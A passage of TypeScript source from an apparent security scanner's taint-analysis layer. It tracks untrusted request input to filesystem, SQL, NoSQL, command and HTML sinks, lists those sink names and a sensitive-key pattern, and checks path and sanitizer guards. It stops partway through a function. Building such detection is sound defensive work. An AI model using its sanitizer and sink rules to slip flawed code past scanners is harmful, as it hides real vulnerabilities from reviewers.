import type { IngestedFile, ScanMode, TaintStep } from '../../shared/types';
import {
  type AstNode,
  getMemberName,
  getStringValue,
  nodeCol,
  nodeLine,
  nodeText,
  walkAst,
} from './astParser';
import { isNotShipped } from './filePurpose';
import { buildCodeEvidence } from './evidenceHelper';
import type { RawDetection } from './layer1ConfigSecrets';
import {
  type ChildProcessApiBinding,
  classifyCommandExecutionRisk,
  evalStaticBooleanCondition,
  extractChildProcessBindings,
  hasShellCommandExecutionFlag,
  inspectShellOption,
  isShellInterpreterBinary,
  isStrictCmdSafeRegex,
  type ModuleChildProcessBindings,
  recordLocalChildProcessAlias,
  resolveChildProcessCall,
  unwrapTsExpr,
} from './commandInjectionAnalyzer';
import { findFrameworkEntries, guardsOfRecords, MODEL_TOOL, QUEUED_JOB, usesAuthentication } from './jsFrameworkEntries';
import { runCrossFileAuthorizationAnalysis } from './crossFileAuthAnalyzer';
import { analyzeRouteAccess } from './jsAccessModel';
import { recordOwners } from './recordOwners';
import { Schemas } from './schemaFields';
import {
  buildProjectTaintGraph,
  type CrossFileAnalysisBudget,
  type CrossFileGraphMetrics,
  DEFAULT_CROSS_FILE_BUDGET,
  type ParsedModule,
  type ProjectTaintGraph,
  resolveExportedOwnerFromModule,
  resolveConstructor,
  resolveStaticCallee,
} from './taintGraph';
import { getRulePerspectives } from './threatMappingRegistry';

export type SanitizerContext = 'sql' | 'nosql' | 'cmd' | 'path' | 'html' | 'ssrf' | 'redirect' | 'code' | 'log';
/** A value from a closed set (a number, or a member of a literal list) is harmless wherever it lands. */
const ALL_CONTEXTS: SanitizerContext[] = ['sql', 'nosql', 'cmd', 'path', 'html', 'ssrf', 'redirect', 'code', 'log'];

function seal(tv: TaintValue, contexts: SanitizerContext[] = ALL_CONTEXTS): TaintValue {
  for (const context of contexts) tv.sanitizedFor.add(context);
  if (contexts.includes('path')) tv.pathState.hasSeparatorBoundaryCheck = true;
  return tv;
}

interface PathTaintState {
  isResolvedOrNormalized: boolean;
  baseDirExpr?: string;
  hasSeparatorBoundaryCheck: boolean;
  hasWeakPrefixCheckOnly: boolean;
  usedBasenameOnly: boolean;
  /** `..` was refused, so joining it below a directory stays there; on its own it can still be absolute */
  noDotDot?: boolean;
}

interface TaintValue {
  sourceLabel: string;
  sourceFile: string;
  sourceLine: number;
  sourceSnippet: string;
  sanitizedFor: Set<SanitizerContext>;
  pathState: PathTaintState;
  steps: TaintStep[];
  /** Distinguishes unconditional taint from branch-dependent may-taint */
  certainty: 'definite' | 'potential';
  /** Preserved branch conditions along which taint was introduced or modified */
  branchConditions: string[];
  /** Checked by a schema: the only fields that still hold text of the visitor */
  fields?: ReadonlySet<string>;
  /** Checked by a schema: the only fields that may hold an object of any shape */
  open?: ReadonlySet<string>;
  /** Concatenated with HTML markup somewhere along the way */
  inHtml?: boolean;
  /** Built into text that reads as a SQL statement, whatever the call that later runs it is named */
  inSql?: boolean;
  /** A property with a harmless name read off the whole body or headers: `payload.ref`. A flag, not the name, or cached runs multiply. */
  plainPart?: boolean;
}

interface EvalResult {
  value: TaintValue | null;
  props?: Map<string, TaintValue>;
  /** True when the evaluated value was demonstrably passed through a recognized HTML sanitizer */
  provenHtmlSanitized?: boolean;
}

interface TaintEnv {
  vars: Map<string, TaintValue>;
  props: Map<string, Map<string, TaintValue>>;
  /** Variables whose value is proven HTML-sanitized (e.g. via DOMPurify.sanitize across files) */
  provenHtmlSanitizedVars: Set<string>;
  /** Maps `rel` variable created by `path.relative(base, targetVar)` -> `targetVar` */
  relativePathOf: Map<string, string>;
  /** Closure-aware local arrow/function expressions declared within the current scope */
  localFns: Map<string, AstNode>;
  /** Local parameter aliases bound to an Express `req` / `request` object */
  requestAliases: Set<string>;
  /** Local child_process aliases or promisified wrappers (`const run = promisify(exec)`) */
  localCpAliases: Map<string, ChildProcessApiBinding>;
  /** Local regex literals bound to variables (`const SAFE_REF = /^[a-z0-9._-]+$/`) */
  localRegexes: Map<string, string>;
  /** Optional Promise executor `resolve` callback capture for propagating `resolve(tainted)` */
  promiseResolveCapture?: { paramName: string; resolved: EvalResult | null };
  /** Inside a protected handler that never looks at who is calling */
  unowned?: boolean;
  /** Set inside a `@Redirect()` handler: the returned `url` is where the client is sent. */
  redirects?: boolean;
  /** Parameter names of the function being analyzed */
  params?: Set<string>;
  /** Contexts proven safe for an expression checked in place: `if (!ok(req.query.x)) return` */
  checked?: Map<string, SanitizerContext[]>;
  /** `const ok = validate(input)`, `const m = RE.exec(input)`: what a later test of the result says about the input */
  outcomes?: Map<string, { names: string[]; closed: boolean }>;
}

interface AnalysisBudget {
  callInvocations: number;
  crossFileCallInvocations: number;
  taintStepsEvaluated: number;
  functionsAnalyzed: number;
  flowsSkippedDueToBudgets: number;
  findingsSuppressedBySanitizer: number;
  cmdiAnalysisDurationMs: number;
  maxCalls: number;
  maxDepth: number;
  maxTaintSteps: number;
  maxAnalysisMs: number;
  startMs: number;
  abortSignal?: AbortSignal;
  budgetExhaustedReasons: string[];
  cancelled: boolean;
}

export interface Layer3CrossFileMetrics extends CrossFileGraphMetrics {
  taintDurationMs: number;
  cmdiAnalysisDurationMs: number;
  authAnalysisDurationMs: number;
  totalDurationMs: number;
  callEdgesTraversed: number;
  crossFileCallEdgesTraversed: number;
  taintStepsEvaluated: number;
  functionsAnalyzed: number;
  flowsSkippedDueToBudgets: number;
  authDetectionsProduced: number;
  routesAnalyzed: number;
  protectedResourceRelationships: number;
  unresolvedAuthHelpers: number;
  findingsSuppressedBySanitizer: number;
}

export interface Layer3Result {
  detections: RawDetection[];
  filesAnalyzed: number;
  metrics: Layer3CrossFileMetrics;
  limitations: string[];
  /** `file:line` keys for DOM HTML sinks proven HTML-sanitized by cross-file data-flow analysis */
  provenSanitizedDomSinks: string[];
  /** `file:line` keys for code-execution sinks reached only by values proven harmless */
  provenSafeSinks: string[];
  /** `file:line` keys for Express routes proven authorized (owner/tenant/admin) by Layer 3 */
  provenAuthorizedRoutes: string[];
  /** `file:line` keys for routes behind a guard, wherever the router is mounted */
  guardedRoutes?: string[];
  /** Handlers reachable only with a role */
  privilegedHandlers?: { file: string; from: number; to: number }[];
}

const FS_SINKS = new Set([
  'readFile',
  'readFileSync',
  'writeFile',
  'writeFileSync',
  'appendFile',
  'appendFileSync',
  'unlink',
  'unlinkSync',
  'rm',
  'rmSync',
  'createReadStream',
  'createWriteStream',
  'sendFile',
  'open',
  'readdir',
  'readdirSync',
  'readJson',
  'readJsonSync',
  'writeJson',
  'writeJsonSync',
  'outputFile',
  'outputFileSync',
]);

const NAMED_YAML_LOAD =
  /(?:import\s*(?:[\w$]+\s*,\s*)?\{[^}]*\bload\b[^}]*\}\s*from\s*|\{[^}]*\bload\b[^}]*\}\s*=\s*require\(\s*)['"](?:js-yaml|yaml)['"]/;

const NOSQL_SINKS = new Set([
  'find',
  'findOne',
  'findOneAndUpdate',
  'findOneAndDelete',
  'findOneAndReplace',
  'updateOne',
  'updateMany',
  'deleteOne',
  'deleteMany',
  'replaceOne',
  'countDocuments',
  'aggregate',
]);

function cloneTaint(tv: TaintValue): TaintValue {
  return {
    sourceLabel: tv.sourceLabel,
    sourceFile: tv.sourceFile,
    sourceLine: tv.sourceLine,
    sourceSnippet: tv.sourceSnippet,
    sanitizedFor: new Set(tv.sanitizedFor),
    pathState: { ...tv.pathState },
    steps: [...tv.steps],
    certainty: tv.certainty,
    branchConditions: [...tv.branchConditions],
    inHtml: tv.inHtml,
    inSql: tv.inSql,
    plainPart: tv.plainPart,
    fields: tv.fields,
    open: tv.open,
  };
}

function appendStep(tv: TaintValue, step: TaintStep): TaintValue {
  const next = cloneTaint(tv);
  const last = next.steps[next.steps.length - 1];
  if (!last || last.file !== step.file || last.line !== step.line || last.label !== step.label) {
    next.steps.push(step);
  }
  return next;
}

function addBranchCondition(tv: TaintValue, condition: string): TaintValue {
  const trimmed = condition.trim().slice(0, 90);
  if (!trimmed) return tv;
  const next = cloneTaint(tv);
  if (!next.branchConditions.includes(trimmed) && next.branchConditions.length < 4) {
    next.branchConditions.push(trimmed);
  }
  return next;
}

function cloneEnv(env: TaintEnv): TaintEnv {
  const vars = new Map<string, TaintValue>();
  for (const [k, v] of env.vars.entries()) vars.set(k, cloneTaint(v));
  const props = new Map<string, Map<string, TaintValue>>();
  for (const [obj, pMap] of env.props.entries()) {
    const copy = new Map<string, TaintValue>();
    for (const [pk, pv] of pMap.entries()) copy.set(pk, cloneTaint(pv));
    props.set(obj, copy);
  }
  return {
    vars,
    props,
    provenHtmlSanitizedVars: new Set(env.provenHtmlSanitizedVars),
    relativePathOf: new Map(env.relativePathOf),
    localFns: new Map(env.localFns),
    requestAliases: new Set(env.requestAliases),
    localCpAliases: new Map(env.localCpAliases),
    localRegexes: new Map(env.localRegexes),
    promiseResolveCapture: env.promiseResolveCapture,
    unowned: env.unowned,
    redirects: env.redirects,
    params: env.params,
    checked: new Map(env.checked),
    outcomes: new Map(env.outcomes),
  };
}

/** Everything in a scope that can change what its analysis finds. */
function envKey(env: TaintEnv): string {
  const taint = (t: TaintValue) => [t.sourceLabel, t.sourceFile, t.sourceLine, [...t.sanitizedFor].sort(), t.pathState, t.certainty, t.branchConditions, t.inHtml, t.inSql, t.plainPart];
  return JSON.stringify([
    [...env.vars].map(([k, t]) => [k, taint(t)]),
    [...env.props].map(([k, fields]) => [k, [...fields].map(([f, t]) => [f, taint(t)])]),
    [...env.provenHtmlSanitizedVars], [...env.relativePathOf], [...env.localFns].map(([k, fn]) => [k, fn.start]), [...env.requestAliases],
    [...env.localCpAliases], [...env.localRegexes], env.unowned, env.redirects, [...(env.params ?? [])], [...(env.checked ?? [])], [...(env.outcomes ?? [])],
  ]);
}

function createEmptyEnv(): TaintEnv {
  return {
    vars: new Map(),
    props: new Map(),
    provenHtmlSanitizedVars: new Set(),
    relativePathOf: new Map(),
    localFns: new Map(),
    requestAliases: new Set(),
    localCpAliases: new Map(),
    localRegexes: new Map(),
  };
}

function joinTaintValues(a: TaintValue, b: TaintValue): TaintValue {
  const merged = cloneTaint(a);
  // A value is sanitized after a control-flow merge ONLY if sanitized along ALL incoming paths
  for (const s of Array.from(merged.sanitizedFor)) {
    if (!b.sanitizedFor.has(s)) {
      merged.sanitizedFor.delete(s);
    }
  }
  merged.pathState = {
    isResolvedOrNormalized: a.pathState.isResolvedOrNormalized && b.pathState.isResolvedOrNormalized,
    baseDirExpr: a.pathState.baseDirExpr || b.pathState.baseDirExpr,
    hasSeparatorBoundaryCheck: a.pathState.hasSeparatorBoundaryCheck && b.pathState.hasSeparatorBoundaryCheck,
    hasWeakPrefixCheckOnly: a.pathState.hasWeakPrefixCheckOnly || b.pathState.hasWeakPrefixCheckOnly,
    usedBasenameOnly: a.pathState.usedBasenameOnly || b.pathState.usedBasenameOnly,
    noDotDot: a.pathState.noDotDot && b.pathState.noDotDot,
  };
  merged.inHtml = a.inHtml || b.inHtml;
  merged.inSql = a.inSql || b.inSql;
  merged.plainPart = a.plainPart && b.plainPart;
  merged.certainty =
    a.certainty === 'definite' && b.certainty === 'definite' ? 'definite' : 'potential';
  for (const cond of b.branchConditions) {
    if (!merged.branchConditions.includes(cond) && merged.branchConditions.length < 4) {
      merged.branchConditions.push(cond);
    }
  }
  return merged;
}

/** A value built from several others is only as safe as its least checked part. */
function combineTaint(parts: (TaintValue | null | undefined)[]): TaintValue | null {
  const held = parts.filter((p): p is TaintValue => Boolean(p));
  if (held.length === 0) return null;
  const merged = cloneTaint(held.reduce((least, p) => (p.sanitizedFor.size < least.sanitizedFor.size ? p : least)));
  for (const p of held) {
    for (const context of [...merged.sanitizedFor]) if (!p.sanitizedFor.has(context)) merged.sanitizedFor.delete(context);
    merged.pathState.hasSeparatorBoundaryCheck &&= p.pathState.hasSeparatorBoundaryCheck;
    merged.pathState.usedBasenameOnly &&= p.pathState.usedBasenameOnly;
    merged.pathState.noDotDot &&= p.pathState.noDotDot;
    merged.pathState.hasWeakPrefixCheckOnly ||= p.pathState.hasWeakPrefixCheckOnly;
    merged.inHtml ||= p.inHtml;
    merged.inSql ||= p.inSql;
  }
  merged.fields = held.every((p) => p.fields) ? new Set(held.flatMap((p) => [...p.fields!])) : undefined;
  merged.open = held.every((p) => p.open) ? new Set(held.flatMap((p) => [...p.open!])) : undefined;
  return merged;
}

const wholeOf = (res: EvalResult): TaintValue | null => res.value ?? combineTaint([...(res.props?.values() ?? [])]);

const SQL_TEXT = /^[\s('"`]*(?:SELECT\b[\s\S]+\bFROM\b|INSERT\s+INTO\b|UPDATE\b[\s\S]+\bSET\b|DELETE\s+FROM\b|REPLACE\s+INTO\b|WITH\b[\s\S]+\bAS\s*\()/i;

/** `a + 'b' + c` and `${a}b${c}` as one list of literal texts and expressions. */
function textParts(node: AstNode): (string | AstNode)[] {
  if (node.type === 'StringLiteral') return [String(node.value)];
  if (node.type === 'ParenthesizedExpression') return textParts(node.expression as AstNode);
  if (node.type === 'BinaryExpression' && node.operator === '+') return [...textParts(node.left as AstNode), ...textParts(node.right as AstNode)];
  if (node.type !== 'TemplateLiteral') return [node];
  const expressions = (node.expressions as AstNode[] | undefined) ?? [];
  return ((node.quasis as { value: { raw: string } }[]) ?? []).flatMap((q, i) => [q.value.raw, ...(expressions[i] ? textParts(expressions[i]) : [])]);
}

/**
 * Sound may-taint control-flow join across non-exiting branches (If / Switch / Try).
 * - Taint is joined via union (if ANY reachable branch taints `x`, `x` is tainted after the merge).
 * - Certainty is `'definite'` only if tainted definitely on ALL incoming branches; otherwise `'potential'`.
 * - Sanitization / HTML-safety proofs are joined via intersection (safe only if ALL reachable branches prove safety).
 */
function mergeBranchEnvs(target: TaintEnv, branches: TaintEnv[]): void {
  if (branches.length === 0) return;

  const allVarNames = new Set<string>();
  for (const b of branches) {
    for (const k of b.vars.keys()) allVarNames.add(k);
  }

  const mergedVars = new Map<string, TaintValue>();
  for (const varName of allVarNames) {
    let acc: TaintValue | null = null;
    let presentCount = 0;
    for (const b of branches) {
      const tv = b.vars.get(varName);
      if (!tv) continue;
      presentCount++;
      acc = acc ? joinTaintValues(acc, tv) : cloneTaint(tv);
    }
    if (acc) {
      if (branches.length > 1 && presentCount < branches.length) {
        acc.certainty = 'potential';
      }
      mergedVars.set(varName, acc);
    }
  }
  target.vars = mergedVars;

  const allPropObjs = new Set<string>();
  for (const b of branches) {
    for (const obj of b.props.keys()) allPropObjs.add(obj);
  }
  const mergedProps = new Map<string, Map<string, TaintValue>>();
  for (const obj of allPropObjs) {
    const allKeys = new Set<string>();
    for (const b of branches) {
      const m = b.props.get(obj);
      if (m) {
        for (const k of m.keys()) allKeys.add(k);
      }
    }
    const objMerged = new Map<string, TaintValue>();
    for (const k of allKeys) {
      let acc: TaintValue | null = null;
      let presentCount = 0;
      for (const b of branches) {
        const tv = b.props.get(obj)?.get(k);
        if (!tv) continue;
        presentCount++;
        acc = acc ? joinTaintValues(acc, tv) : cloneTaint(tv);
      }
      if (acc) {
        if (branches.length > 1 && presentCount < branches.length) {
          acc.certainty = 'potential';
        }
        objMerged.set(k, acc);
      }
    }
    if (objMerged.size > 0) mergedProps.set(obj, objMerged);
  }
  target.props = mergedProps;

  // Proven HTML-sanitized is a MUST-property: holds after merge only if true in ALL non-exiting branches
  const mergedSanitized = new Set<string>();
  for (const varName of branches[0].provenHtmlSanitizedVars) {
    if (branches.every((b) => b.provenHtmlSanitizedVars.has(varName))) {
      mergedSanitized.add(varName);
    }
  }
  target.provenHtmlSanitizedVars = mergedSanitized;

  target.checked = new Map([...(branches[0].checked ?? [])].filter(([k]) => branches.every((b) => b.checked?.has(k))));

  for (const b of branches) {
    for (const [k, v] of b.relativePathOf.entries()) target.relativePathOf.set(k, v);
    for (const [k, v] of b.localFns.entries()) target.localFns.set(k, v);
    for (const r of b.requestAliases) target.requestAliases.add(r);
    for (const [k, v] of b.localCpAliases.entries()) target.localCpAliases.set(k, v);
    for (const [k, v] of b.localRegexes.entries()) target.localRegexes.set(k, v);
  }
}

function makeSourceTaint(label: string, file: IngestedFile, line: number, snippet: string): TaintValue {
  const trimmed = snippet.trim().slice(0, 140);
  return {
    sourceLabel: label,
    sourceFile: file.path,
    sourceLine: line,
    sourceSnippet: trimmed,
    sanitizedFor: new Set(),
    pathState: {
      isResolvedOrNormalized: false,
      hasSeparatorBoundaryCheck: false,
      hasWeakPrefixCheckOnly: false,
      usedBasenameOnly: false,
    },
    steps: [
      {
        role: 'source',
        label: `Untrusted input: ${label}`,
        file: file.path,
        line,
        snippet: trimmed,
      },
    ],
    certainty: 'definite',
    branchConditions: [],
  };
}

/** `data` and `value` are where zod and Joi put the checked object. */
const holdsField = (tv: TaintValue, name: string | null | undefined): boolean =>
  !tv.fields || !name || tv.fields.has(name) || /^(?:data|value|output)$/.test(name);

/** `id: z.string()` next to `extra: z.any()`: only the second can be a query operator. */
const fieldOf = (tv: TaintValue, name: string | null | undefined): TaintValue => {
  if (!tv.open || !name || tv.open.has(name) || /^(?:data|value|output)$/.test(name)) return tv;
  const next = cloneTaint(tv);
  next.sanitizedFor.add('nosql');
  return next;
};

const SENSITIVE_KEY = /passw(?:or)?d|passwd|^pwd$|secret|token$|api_?key|^authorization$|^cookie$|^ssn$|^cvv$|card_?number|private_?key/i;
const propertyOf = (tv: TaintValue, name: string | null | undefined): TaintValue | null =>
  !holdsField(tv, name) ? null : name && /^req\.(?:body|headers)$/.test(tv.sourceLabel) && !SENSITIVE_KEY.test(name) ? { ...fieldOf(tv, name), plainPart: true } : fieldOf(tv, name);

/** The literal text a string expression starts with; `code` resolves a leading `const API = '...'`. */
function literalHead(node: AstNode, code?: string): string {
  let head = node;
  while (head.type === 'BinaryExpression' && head.operator === '+') head = head.left as AstNode;
  if (head.type === 'Identifier' && code && node !== head) {
    const bound = new RegExp(`\\bconst\\s+${String(head.name)}\\s*=\\s*(['"\`])([a-z]+://[^'"\`$]+)\\1`, 'i').exec(code);
    // The text after the constant supplies the separator that ends the host.
    if (bound) return /^[a-z]+:\/\/[^/]+\//i.test(bound[2]) || /^\s*\S+\s*\+\s*['"`]\//.test(code.slice(node.start ?? 0, node.end ?? 0)) ? `${bound[2]}/` : bound[2];
  }
  if (head.type === 'StringLiteral') return String(head.value);
  return head.type === 'TemplateLiteral' ? String((head.quasis as { value: { raw: string } }[])[0]?.value.raw) : '';
}

/**
 * A repeated group whose only required part is itself repeated, `(a+)*` or `(-?[a-z]+)*`, can split one run of
 * text exponentially many ways. A required separator, `(\w+\.)*`, leaves only one.
 */
export function backtracksExponentially(pattern: string): boolean {
  const open: { required: boolean; repeated: boolean }[][] = [[]];
  const alternated: boolean[] = [false];
  const token = /\\.|\[(?:\\.|[^\]\\])*\]|\((?:\?(?:[:=!]|<[=!]|<\w+>))?|\)|\||(?:[*+?]|\{\d+(?:,\d*)?\})\??|[\s\S]/g;
  for (const [t] of pattern.matchAll(token)) {
    const atoms = open[open.length - 1];
    if (t[0] === '(') {
      open.push([]);
      alternated.push(false);
    } else if (t === ')' && open.length > 1) {
      const body = open.pop()!;
      const required = body.filter((a) => a.required);
      const risky = !alternated.pop() && required.length === 1 && required[0].repeated;
      // Unquantified, such a group still only repeats: an outer group wrapping it is judged the same way.
      open[open.length - 1].push({ required: true, repeated: risky, ...(risky ? { risky } : {}) });
    } else if (t === '|') {
      alternated[alternated.length - 1] = true;
    } else if (/^[*+?{]/.test(t)) {
      const atom = atoms[atoms.length - 1] as { required: boolean; repeated: boolean; risky?: boolean } | undefined;
      if (!atom) continue;
      const unbounded = /^[*+]|^\{\d+,\}/.test(t);
      if (unbounded && atom.risky) return true;
      atom.required = !/^(?:\?|\*|\{0[,}])/.test(t);
      const range = /^\{(\d+),(\d+)\}/.exec(t);
      atom.repeated = unbounded || Boolean(range && Number(range[2]) > Number(range[1]));
    } else if (t !== '^' && t !== '$') {
      atoms.push({ required: true, repeated: false });
    }
  }
  return false;
}

function classifyFileLayer(file: IngestedFile): 'frontend' | 'backend' | 'shared' {
  const lower = file.path.toLowerCase();
  if (/(?:^|\/)(?:pages|app)\/api\//.test(lower)) return 'backend';
  if (/(?:^|\/)(?:public|static)\/.*\.[cm]?js$/.test(lower)) return 'frontend';
  if (
    lower.endsWith('.tsx') ||
    lower.endsWith('.jsx') ||
    lower.includes('/client/') ||
    lower.includes('/frontend/') ||
    lower.includes('/components/') ||
    lower.includes('/pages/')
  ) {
    return 'frontend';
  }
  if (
    lower.includes('/server/') ||
    lower.includes('/backend/') ||
    lower.includes('/routes/') ||
    lower.includes('/controllers/') ||
    lower.includes('/services/') ||
    lower.includes('/api/') ||
    /\b(?:express|child_process|fs|pg|mongoose|mongodb|mysql|sqlite|http|https)\b/.test(file.content)
  ) {
    return 'backend';
  }
  return 'shared';
}

function isConstantLiteralNode(node: AstNode | null | undefined): boolean {
  if (!node) return false;
  if (
    node.type === 'StringLiteral' ||
    node.type === 'NumericLiteral' ||
    node.type === 'BooleanLiteral' ||
    node.type === 'NullLiteral'
  ) {
    return true;
  }
  if (node.type === 'TemplateLiteral') {
    const exprs = (node.expressions as AstNode[] | undefined) || [];
    return exprs.length === 0 || exprs.every((e) => isConstantLiteralNode(e));
  }
  return false;
}

function detectDirectUntrustedSource(
  code: string,
  node: AstNode,
  allowFrontend: boolean,
  allowBackend: boolean,
  requestAliases?: Set<string>,
): string | null {
  const text = nodeText(code, node).trim();
  // Only a read is a source; `req.body.kind === 'png' ? 'png' : 'jpg'` merely starts with one.
  if (!/^(?:Optional)?(?:Member|Call)Expression$|^NewExpression$/.test(node.type)) return null;
  if (node.type === 'CallExpression' && getMemberName(node.callee as AstNode) === 'replace') return null;

  if (allowBackend) {
    // Koa: `ctx.request.body`, `ctx.query`
    const koa = text.match(/^ctx\.(?:request\.)?(body|query|params|headers|path|url|originalUrl)\b((?:\.[A-Za-z0-9_$]+|\[[^\]]+\])*)/);
    if (koa) return `req.${koa[1]}${koa[2]}`;
    // Hono: `c.req.query('x')`, `await c.req.json()`
    const hono = text.match(/^(?:c|ctx|context)\.req\.(query|queries|param|header|json|parseBody|formData|text)\(/);
    if (hono) return `req.${({ param: 'params', header: 'headers', query: 'query', queries: 'query' } as Record<string, string>)[hono[1]] ?? 'body'}`;
    // Function-as-a-service: the event of an HTTP trigger
    const event = text.match(/^(?:event|evt)\.(body|rawQueryString|(?:multiValue)?[qQ]ueryStringParameters|pathParameters)\b((?:\??\.[A-Za-z0-9_$]+|\[[^\]]+\])*)/);
    if (event) return `req.${event[1] === 'body' ? 'body' : event[1] === 'pathParameters' ? 'params' : 'query'}${event[2]}`;
    if (/^(?:req|request)\.nextUrl\.searchParams\.get\(|^new URL\((?:req|request)\.url\)\.searchParams\.get\(/.test(text)) return 'req.query';
    if (/^(?:req|request)\.(?:json|formData|text)\(\)$/.test(text)) return 'req.body';
    // Nuxt / Nitro
    const h3 = text.match(/^(readBody|readFormData|getQuery|getRouterParams?|getHeader|getRequestHeader|getCookie)\(\s*event\b/);
    if (h3) return h3[1].startsWith('read') ? 'req.body' : h3[1] === 'getQuery' ? 'req.query' : h3[1].startsWith('getRouter') ? 'req.params' : 'req.headers';
    // Back to the page the visitor came from: a stranger cannot choose it for somebody else.
    if (/^(?:req|request)\.(?:get|header)\(\s*['"`](?!refer)/i.test(text)) return 'req.headers';

    const reqMatch = text.match(
      /^(?:req|request)\.(body|query|params|headers|cookies|originalUrl|url|baseUrl|path(?!\w)|file\.originalname)(?:\.[A-Za-z0-9_$]+|\[[^\]]+\])*/,
    );
    if (reqMatch) return reqMatch[0];
    // Hapi keeps the parsed body in `payload`.
    const hapi = text.match(/^request\.payload((?:\.[A-Za-z0-9_$]+|\[[^\]]+\])*)/);
    if (hapi) return `req.body${hapi[1]}`;

    if (requestAliases && requestAliases.size > 0) {
      for (const alias of requestAliases) {
        if (text.startsWith(`${alias}.`)) {
          const rest = text.slice(alias.length + 1);
          const aliasMatch = rest.match(
            /^(body|query|params|headers|cookies|originalUrl|url|baseUrl|path(?!\w)|file\.originalname)(?:\.[A-Za-z0-9_$]+|\[[^\]]+\])*/,
          );
          if (aliasMatch) return `req.${aliasMatch[0]}`;
        }
      }
    }
  }

  if (allowFrontend) {
    const domMatch = text.match(
      /^(?:window\.)?location\.(?:search|hash|href|pathname)\b|^document\.cookie\b|^(?:event|evt|e|msg)\.data(?:\.[A-Za-z0-9_$]+)*|^(?:e|evt|event)\.target\.value\b/,
    );
    if (domMatch) return domMatch[0];
    if (/^new\s+URLSearchParams\s*\(\s*(?:window\.)?location\.(?:search|hash)\s*\)/.test(text)) {
      return 'URLSearchParams(location)';
    }
    if (/\.value$/.test(text) && /(?:input|field|search|query|form|textarea|el)/i.test(text)) {
      return text;
    }
  }

  return null;
}

const FROM_REQUEST = /^(?:String\()?(?:req|request|ctx)\.(query|body|params|headers|cookies)(?:\??\.\w+|\??\.?\[[^\]]+\])*(?:\??\.(?:trim|toLowerCase|toUpperCase|split|toString)\([^)]*\)(?:\[\d\])?)*\)?(?:\s*(?:\|\||\?\?)\s*(?:['"`][^'"`]*['"`]|\w+))?$/;
const REQUEST_SLOT = /^(?:req|request|res\.locals|ctx\.state)\.(?:session\.\w+|(?!(?:query|body|params|headers|cookies|url|path|method|session)\b)\w+)$/;

/** `req.filter = req.query.f` in one middleware is read by the next one: which names hold plain request input, and nothing else. */
function requestSlots(mods: ParsedModule[]): Map<string, string> {
  const slots = new Map<string, string | null>();
  for (const { ast, file } of mods) {
    if (!/\b(?:req|request|res\.locals|ctx\.state)\.\w+\s*=(?!=)|=\s*(?:req|request|ctx)\.\w+/.test(file.content)) continue;
    // A variable of the module that a handler fills in; one that is declared twice or is also a parameter may be another.
    const shared = new Set((((ast.program as AstNode | undefined)?.body as AstNode[] | undefined) ?? [])
      .flatMap((s) => (s.type === 'VariableDeclaration' && s.kind !== 'const' ? (s.declarations as AstNode[]).map((d) => String((d.id as AstNode).name ?? '')) : []))
      .filter((name) => name && [...file.content.matchAll(new RegExp(`\\b(?:let|var|const)\\s+${name.replace(/\$/g, '\\$')}\\b`, 'g'))].length === 1));
    if (shared.size > 0) walkAst(ast, (n) => { for (const p of (n.params as AstNode[] | undefined) ?? []) for (const [name] of nodeText(file.content, p).matchAll(/[\w$]+/g)) shared.delete(name); });
    const functions: AstNode[] = [];
    walkAst(ast, (n) => { if (/Function/.test(n.type)) functions.push(n); });
    /** `const name = req.cookies.user; …; req.user = name`, unless something looks at the name in between. */
    const heldValue = (at: AstNode, name: string) => {
      const fn = functions.filter((f) => f.start! <= at.start! && f.end! >= at.end!).pop();
      const text = fn ? file.content.slice(fn.start!, at.start!) : '';
      return new RegExp(`\\w\\(\\s*${name}\\b|\\b${name}\\s*(?:[!=]==?|\\.(?:match|test))`).test(text) ? undefined : new RegExp(`\\bconst\\s+${name}\\s*=\\s*([^;\\n]+)`).exec(text)?.[1].trim();
    };
    walkAst(ast, (n) => {
      if (n.type !== 'AssignmentExpression' || n.operator !== '=') return;
      const written = nodeText(file.content, n.left as AstNode);
      const left = shared.has(written) ? `${file.path}#${written}` : written;
      if (left === written && !REQUEST_SLOT.test(left)) return;
      let value = nodeText(file.content, n.right as AstNode).trim();
      if (/^\w+$/.test(value)) value = heldValue(n, value) ?? value;
      const from = FROM_REQUEST.exec(value)?.[1];
      // A session also written from the database stays open to whoever sends the cookie it is refilled from.
      if (/\.session\./.test(left)) { if (from === 'cookies') slots.set(left, 'req.cookies'); return; }
      slots.set(left, from && slots.get(left) !== null ? `req.${from}` : null);
    });
  }
  return new Map([...slots].filter((s): s is [string, string] => s[1] !== null));
}

const isRequestName = (text: string, env: TaintEnv) => /^(?:req|request|ctx\.req)$/.test(text) || env.requestAliases.has(text);

function stmtAlwaysExits(stmt: AstNode | null | undefined): boolean {
  if (!stmt) return false;
  if (stmt.type === 'ReturnStatement' || stmt.type === 'ThrowStatement') return true;
  if (stmt.type === 'BlockStatement') {
    const body = (stmt.body as AstNode[] | undefined) || [];
    return body.some((s) => stmtAlwaysExits(s));
  }
  return false;
}

function isSeparatorBoundPrefixExpr(code: string, argNode: AstNode | undefined): boolean {
  if (!argNode) return false;
  const txt = nodeText(code, argNode);
  // Valid separator-terminated boundary: `baseDir + path.sep`, `baseDir + '/'`, `${baseDir}/`, `${baseDir}${path.sep}`
  if (/\+\s*(?:(?:[\w$]+|require\([^)]*\))\.sep\b|['"]\/['"]|['"]\\\\['"])/.test(txt)) return true;
  if (/\$\{[^}]+\}\s*(?:\/|\\\\|\$\{path\.sep\})/.test(txt)) return true;
  if (/\.endsWith\s*\(\s*(?:path\.sep|['"]\/['"])\s*\)/.test(txt)) return true;
  return false;
}

interface GuardInfo {
  kind:
    | 'path-strong'
    | 'path-weak'
    | 'no-dotdot'
    | 'nosql-scalar'
    | 'object-id'
    | 'sql-numeric'
    | 'ssrf-allowlist'
    | 'redirect-relative'
    | 'cmd-validated'
    | 'confined'
    | 'closed'
    | 'safe-charset'
    | 'fixed-host';
  varName: string;
  negated: boolean;
}

function extractModuleRegexLiterals(ast: AstNode): Map<string, string> {
  const map = new Map<string, string>();
  walkAst(ast, (node) => {
    if (node.type !== 'VariableDeclarator') return;
    const id = node.id as AstNode | undefined;
    const init = unwrapTsExpr(node.init as AstNode | undefined);
    if (id?.type !== 'Identifier' || typeof id.name !== 'string' || !init) return;
    if (init.type === 'RegExpLiteral' && typeof init.pattern === 'string') {
      map.set(id.name, init.pattern);
    } else if (
      init.type === 'NewExpression' &&
      (init.callee as AstNode | undefined)?.name === 'RegExp' &&
      Array.isArray(init.arguments) &&
      init.arguments.length >= 1
    ) {
      const pat = getStringValue(init.arguments[0] as AstNode);
      if (pat) map.set(id.name, pat);
    }
  });
  walkAst(ast, (node) => {
